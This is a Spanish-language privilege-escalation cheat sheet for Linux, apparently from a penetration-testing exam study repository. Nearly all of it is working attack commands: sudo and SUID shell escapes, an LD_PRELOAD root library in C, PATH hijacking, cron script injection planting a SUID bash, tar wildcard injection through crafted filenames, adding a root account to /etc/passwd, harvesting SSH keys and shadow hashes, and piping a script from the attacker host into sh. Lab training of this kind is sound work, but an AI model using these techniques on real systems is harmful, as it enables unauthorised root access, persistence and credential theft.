# Comandos — Escalada de privilegios en Linux

> Ya tienes una shell de usuario. Objetivo: **root**. Consulta **GTFOBins** para cada binario: <https://gtfobins.github.io>
> Variables: `$LHOST` (tu Kali), `$IP` (víctima).

## 🧭 Ruta rápida

1. **Estabiliza** la shell (TTY — ver [08-Shells-y-TTY.md](08-Shells-y-TTY.md)) y sitúate: `id`, `sudo -l`, `uname -a`.
2. **`sudo -l`** → si puedes ejecutar algo como root → GTFOBins casi siempre da la vía. (sección 1)
3. **SUID/capabilities** (`find / -perm -4000`, `getcap -r /`) → GTFOBins. (secciones 2-3)
4. **Cron** (`cat /etc/crontab`, `pspy`) → script escribible o con wildcard. (sección 4)
5. **Servicios internos** (`ss -tlnp`) → algo en localhost → port-forward y atácalo. (sección 5)
6. **Credenciales** en ficheros/historial/configs → reutiliza (su/ssh). (sección 6)
7. Lanza **linpeas** en paralelo para no dejarte nada, pero **entiende** cada hallazgo. (sección 0)
8. **Kernel** solo como último recurso (puede tumbar la máquina). (sección 7)
- **Si te atascas:** repasa el checklist de la sección "manual" entero; casi siempre el vector está en `sudo -l`, un SUID o un cron.

---

## 0. Enumeración automática (en paralelo)

```bash
# Sube linpeas y ejecútalo (ver 07-Transferencia)
curl http://$LHOST/linpeas.sh | sh
./linpeas.sh -a | tee loot/linpeas.txt
# Otras:
./lse.sh -l1              # Linux Smart Enumeration
./pspy64                  # procesos y cron en vivo (sin privilegios)
```

## 1. sudo -l (lo primero)

```bash
sudo -l
```
- Binario ejecutable como root → **GTFOBins** (sección "sudo"). Ejemplos:
```bash
sudo /usr/bin/find . -exec /bin/sh \; -quit
sudo /usr/bin/vim -c ':!/bin/sh'
sudo /usr/bin/less /etc/profile    # luego: !/bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
sudo env /bin/sh
sudo /bin/bash
```
- **LD_PRELOAD / LD_LIBRARY_PATH** en `env_keep` → carga una librería maliciosa:
```bash
cat > /tmp/x.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
void _init(){ unsetenv("LD_PRELOAD"); setgid(0); setuid(0); system("/bin/bash -p"); }
EOF
gcc -fPIC -shared -o /tmp/x.so /tmp/x.c -nostartfiles
sudo LD_PRELOAD=/tmp/x.so <binario_permitido>
```
- **Sudo vulnerable** (Baron Samedit CVE-2021-3156, sudo < 1.9.5p2): `sudo --version` y exploit si aplica.

## 2. SUID / SGID

```bash
find / -perm -4000 -type f 2>/dev/null        # SUID
find / -perm -2000 -type f 2>/dev/null        # SGID
find / -perm -u=s -type f 2>/dev/null
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `find -perm -4000` | *permission* | busca el bit SUID (4000) |
| `find -type f` | *file* | solo ficheros (no carpetas) |
| `2>/dev/null` | — | descarta los errores de "permiso denegado" |
| `getcap -r /` | *recursive* | busca capabilities en todo el árbol |
- Binario SUID en GTFOBins → shell root (`./bash -p`, `find`, `nmap --interactive`, `cp`, `vim`, `less`, `base64`, `tar`, `python`, etc.).
- SUID que invoca otro binario **sin ruta absoluta** → PATH hijacking:
```bash
export PATH=/tmp:$PATH
echo '/bin/bash -p' > /tmp/<binario_invocado>; chmod +x /tmp/<binario_invocado>
./<binario_suid>
```

## 3. Capabilities

```bash
getcap -r / 2>/dev/null
# cap_setuid en python/perl → root
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# cap_dac_read_search → leer cualquier fichero (p. ej. /etc/shadow)
```

## 4. Cron jobs

```bash
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly
cat /var/spool/cron/crontabs/* 2>/dev/null
./pspy64     # descubre tareas que no están en crontab
```
- Script de cron **escribible** → inyecta tu payload:
```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> <script_cron>
# cuando corra: /tmp/rootbash -p
```
- **Wildcard injection** (p. ej. `tar * ` en un cron): crea ficheros que se interpretan como opciones:
```bash
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > /dir/exploit.sh
touch /dir/--checkpoint=1; touch '/dir/--checkpoint-action=exec=sh exploit.sh'
```

## 5. Servicios internos / software

```bash
ss -tlnp                          # puertos en 127.0.0.1
ps aux --forest                   # procesos (¿algo como root?)
dpkg -l 2>/dev/null; rpm -qa 2>/dev/null   # software instalado y versión
```
- Servicio solo en localhost → reenvíalo a tu Kali y atácalo ([06-Pivoting](06-Pivoting-PortForwarding.md)):
```bash
ssh -L 8000:127.0.0.1:<puerto> <user>@$IP
```

## 6. Credenciales y ficheros

```bash
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
grep -riE 'password|passwd|pass=|secret|api_key' /var/www /etc /opt 2>/dev/null
cat /home/*/.ssh/id_rsa 2>/dev/null
find / -name "*.bak" -o -name "*.old" -o -name "config.php" 2>/dev/null
# /etc/passwd escribible → añade un root
openssl passwd -1 -salt x pass123           # genera hash
echo 'hx:<hash>:0:0::/root:/bin/bash' >> /etc/passwd && su hx
# /etc/shadow legible → crackea
unshadow /etc/passwd /etc/shadow > un.txt; john --wordlist=rockyou.txt un.txt
```

## 7. Otros vectores frecuentes

```bash
# Grupo docker → root del host
id | grep -q docker && docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# Grupo lxd/lxc → montar el host en un contenedor privilegiado
# NFS no_root_squash (desde Kali root, export montado): crea SUID → ./suid en la víctima
# Binario con ruta de módulo Python escribible (script root que importa) → library hijacking
```

## 8. Kernel (último recurso)

```bash
uname -a
searchsploit linux kernel <version>
# Candidatos: DirtyPipe (5.8-5.16.11), PwnKit/pkexec (polkit), DirtyCow (<4.8.3), etc.
# Compila en una máquina de igual versión/arquitectura; lee el exploit antes de usarlo.
```

## Qué llevarte

- [ ] Root obtenido y **vector documentado** (para el informe).
- [ ] `proof.txt` leído con `cat` **y** `ip a` en pantalla ([../Informe/Capturas-obligatorias.md](../Informe/Capturas-obligatorias.md)).
- [ ] Credenciales/hashes nuevos → `loot/` (pueden servir en otras máquinas).
